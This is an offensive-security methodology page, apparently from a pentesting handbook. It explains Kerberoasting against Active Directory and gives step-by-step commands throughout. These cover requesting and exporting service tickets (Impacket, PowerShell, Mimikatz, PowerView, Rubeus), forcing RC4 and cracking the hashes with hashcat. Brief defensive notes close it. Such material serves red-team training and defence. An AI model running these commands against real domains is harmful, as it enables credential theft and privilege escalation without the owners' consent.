---
layout: book
title: "Kerberoasting"
subtitle: "Request service tickets for SPN accounts and crack them offline"
permalink: /methodology/ad-enumeration/kerberoasting/
---

Kerberoasting targets service accounts. Any domain user can request a Kerberos service ticket (TGS) for any Service Principal Name (SPN) in the domain. The ticket is encrypted with the NTLM hash of the account that runs the service. Take the ticket offline and try to crack it. A cracked password gives you the service account, and service accounts are often members of privileged groups, sometimes through nested membership.

## What you need

- Any valid domain account, with a cleartext password, an NTLM hash, a Kerberos ticket, or a keytab on a domain-joined Linux host.
- The DC's address.

The attack also works across a forest trust, when Kerberos authentication is allowed across the trust (see [Cross-forest trust abuse](/methodology/ad-enumeration/cross-forest-trusts/)).

## Where you can run it from

- A non-domain-joined Linux host, using valid domain credentials. This is the most common route.
- A domain-joined Linux host as root, after reading the keytab file.
- A domain-joined Windows host, authenticated as a domain user or in the context of a domain account.
- As SYSTEM on a domain-joined Windows host.
- A non-domain-joined Windows host, using `runas /netonly`.

## Tools

- Impacket `GetUserSPNs.py`, from a non-domain-joined Linux host.
- `setspn.exe`, PowerShell and Mimikatz, from Windows.
- PowerView, Rubeus and other PowerShell scripts, from Windows.

## Limits of the attack

Kerberoastable accounts do not guarantee access. You may get a Domain Admin ticket that will not crack. You may get several tickets, and only the weakest one cracks, which may have no useful privileges. Or none of the tickets crack. Treat it as a probability, not a sure route.

## Linux: GetUserSPNs.py

List the accounts that have SPNs set. This does not request tickets yet:

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A
```

Request tickets for every SPN account. The `-request` flag asks the KDC for the tickets and prints them in hashcat format:

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A -request
```

Request a ticket for one account and save it to a file:

```bash
GetUserSPNs.py -dc-ip DC_IP CORP.LOCAL/USER_A -request-user SVC_SQL -outputfile tickets
```

Crack with hashcat mode `13100` (Kerberos 5 TGS-REP, RC4):

```bash
hashcat -m 13100 tickets /path/to/wordlist.txt
```

Validate the recovered password against the domain:

```bash
sudo nxc smb DC_IP -u SVC_SQL -p 'RECOVERED_PASSWORD'
```

A `(Pwn3d!)` marker on the result means the account has admin rights on that host. Check the account's group membership as well, because a service account can be privileged on the domain without local admin on any single host.

## Windows: setspn.exe and PowerShell

List every SPN in the domain with `setspn.exe`. Filter to user accounts and ignore computer accounts, which show up with `$` names:

```text
setspn.exe -Q */*
```

Request a service ticket for one SPN in the current logon session, using the .NET class `KerberosRequestorSecurityToken`:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/SQL01.CORP.LOCAL:1433"
```

What the commands do:

- `Add-Type -AssemblyName` loads the .NET assembly you need into the session.
- `System.IdentityModel` is the namespace for security token classes.
- `New-Object` creates an instance of the token class.
- The token request makes the KDC issue a TGS for the SPN you named.

Request tickets for every SPN found by `setspn.exe`:

```powershell
setspn.exe -T CORP.LOCAL -Q */* | Select-String '^CN' -Context 0,1 | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }
```

The tickets are now in memory. Export them with Mimikatz:

```text
mimikatz # base64 /out:true
mimikatz # kerberos::list /export
```

With `base64 /out:true`, Mimikatz prints the tickets as base64 blobs. Without it, the tickets are written to `.kirbi` files, and you need to copy those files off the host.

### Turning a base64 blob into a crackable hash

Remove the line breaks from the blob:

```bash
echo "BASE64_BLOB" | tr -d '\n' > encoded_file
```

Decode it into a `.kirbi` file:

```bash
cat encoded_file | base64 -d > svc_sql.kirbi
```

Extract the hash with `kirbi2john.py`:

```bash
python2.7 kirbi2john.py svc_sql.kirbi
```

Rewrite the hash into the format hashcat expects. The rewrite adds the RC4 type (`$23$`) and puts the account name in place:

```bash
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > svc_sql_tgs_hashcat
```

Crack it:

```bash
hashcat -m 13100 svc_sql_tgs_hashcat /path/to/wordlist.txt
```

Without base64 encoding, the `.kirbi` file is written to disk. Transfer it to your attack machine before you run `kirbi2john.py`.

## Windows: PowerView

Enumerate the accounts with SPNs:

```powershell
Import-Module .\PowerView.ps1
Get-DomainUser * -spn | select samaccountname
```

Get a ticket for one account in hashcat format:

```powershell
Get-DomainUser -Identity SVC_SQL | Get-DomainSPNTicket -Format Hashcat
```

Get tickets for every SPN account and export them to CSV:

```powershell
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\spn_tickets.csv -NoTypeInformation
```

## Windows: Rubeus

Rubeus does Kerberoasting, and also the related attacks in one tool. Options include alternate credentials, combining with pass-the-ticket, filtering out AES-only accounts, requesting tickets for passwords set in a date range, limiting the number of requests, and AES Kerberoasting.

Count the Kerberoastable accounts and show their encryption types:

```powershell
.\Rubeus.exe kerberoast /stats
```

In one lab this showed nine Kerberoastable accounts: seven supported only RC4, and two supported AES-128 and AES-256.

Target accounts with `admincount=1`. These are often privileged, so they are the best candidates. `/nowrap` stops the base64 output from being split across lines:

```powershell
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
```

Target one account:

```powershell
.\Rubeus.exe kerberoast /user:TESTSPN /nowrap
```

## Encryption types

Kerberoasting tools request RC4 (type 23) by default. RC4 is weaker and faster to crack. Hashes start with `$krb5tgs$23$*`.

- Type 23 (RC4) cracks fastest with hashcat mode `13100`.
- Type 17 (AES-128) uses mode `19600`, and type 18 (AES-256) uses mode `19700`. These are much slower to crack.

Check the encryption types an account supports with `msDS-SupportedEncryptionTypes`:

```powershell
Get-DomainUser TESTSPN -Properties samaccountname,serviceprincipalname,msds-supportedencryptiontypes
```

A value of `0` means the account is not set to any specific type, and the KDC falls back to RC4. Force RC4 with `/tgtdeleg` when you want RC4 and the account would otherwise return AES:

```powershell
.\Rubeus.exe kerberoast /user:TESTSPN /nowrap /tgtdeleg
```

`/tgtdeleg` asks Rubeus to request a ticket that offers only RC4 in the TGS request body.

## Defensive notes

- Use Managed Service Accounts (MSA) and Group Managed Service Accounts (gMSA) wherever possible. Their passwords are long, random and rotated automatically.
- For accounts that cannot use a managed account, use a long random password, 25 characters or more, that does not appear in any wordlist.
- Remove SPNs from accounts that do not need them, and remove service accounts from privileged groups.
- Enable auditing of Kerberos service ticket operations (event 4769). An unusual number of TGS requests, especially with RC4 encryption, is the signal for automated Kerberoasting.
